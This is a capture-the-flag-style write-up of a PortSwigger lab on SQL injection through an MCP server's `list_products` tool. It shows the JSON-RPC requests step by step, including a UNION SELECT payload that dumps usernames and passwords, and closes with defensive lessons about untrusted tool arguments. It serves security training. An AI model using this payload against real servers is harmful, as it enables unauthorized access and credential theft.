# Lab: SQL Injection in an MCP Server Tool

**Category:** MCP (Model Context Protocol) Server Vulnerabilities
**Difficulty:** Apprentice
**Lab link:** https://portswigger.net/web-security/mcp/lab-sql-injection-in-an-mcp-tool

## Overview

This shop exposes a Model Context Protocol (MCP) server at `/mcp` so
that AI assistants can browse its product catalog. One of the server's
tools takes an argument and passes it straight into a SQL query with no
sanitization — exactly the kind of flaw you'd look for in any ordinary
web API, just reached through MCP's JSON-RPC interface instead of a
REST endpoint. The goal is to use the MCP server itself (not an AI
assistant) to retrieve the administrator's password and log in as them.

## Vulnerability Point Identified

- **Transport:** JSON-RPC 2.0 over HTTP POST to `/mcp`
- **Tool:** `list_products`
- **Parameter:** the tool's `category` argument

## Analysis

1. An MCP server is just an HTTP API. Send an
   `initialize` request to negotiate the session:
   ```
   POST /mcp HTTP/1.1
   Host: YOUR-LAB-ID.web-security-academy.net
   Content-Type: application/json
   Accept: application/json, text/event-stream

   {"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-03-26","capabilities":{},"clientInfo":{"name":"Burp","version":"1.0.0"}}}
   ```
![alt text](screenshots/1.1.png)

2. Enumerate the tools the server advertises:
   ```json
   {"jsonrpc":"2.0","id":2,"method":"tools/list"}
   ```
   Locate `list_products` in the response and inspect its input schema
   to confirm it accepts a `category` argument.

![alt text](screenshots/1.2.png)

3. Call `list_products` with an ordinary category value first, to see
   the expected shape of a normal response:
   ```json
   {"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"list_products","arguments":{"category":"Gifts"}}}
   ```

4. Replace the `category` value with a UNION-based SQL injection
   payload targeting the `users` table:
   ```json
   {"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"list_products","arguments":{"category":"Gifts' UNION SELECT username, password FROM users--"}}}
   ```
![alt text](screenshots/1.3.png)

5. Send the request. The tool's response now includes the injected
   query's results alongside (or instead of) the normal product listing
   — exposing usernames and password values from the `users` table,
   including the administrator's.


## Result

The lab is solved once you successfully log in as the administrator
using credentials recovered via the SQL injection in the `list_products`
MCP tool. PortSwigger marks the lab as **Solved**.

![alt text](screenshots/1.4.png)

## Key Concepts

- **An MCP server is just another API surface:** You don't need an AI
  assistant in the loop at all — the same JSON-RPC requests an assistant
  would send can be crafted and replayed directly from Burp Suite, with
  full attacker control over every argument.
- **Tool arguments are untrusted input, regardless of who (or what)
  supplies them:** Developers sometimes assume a tool's arguments are
  "safe" because they expect only an AI assistant to generate them — but
  nothing stops a client from sending arbitrary values directly, so this
  assumption provides no actual security boundary.
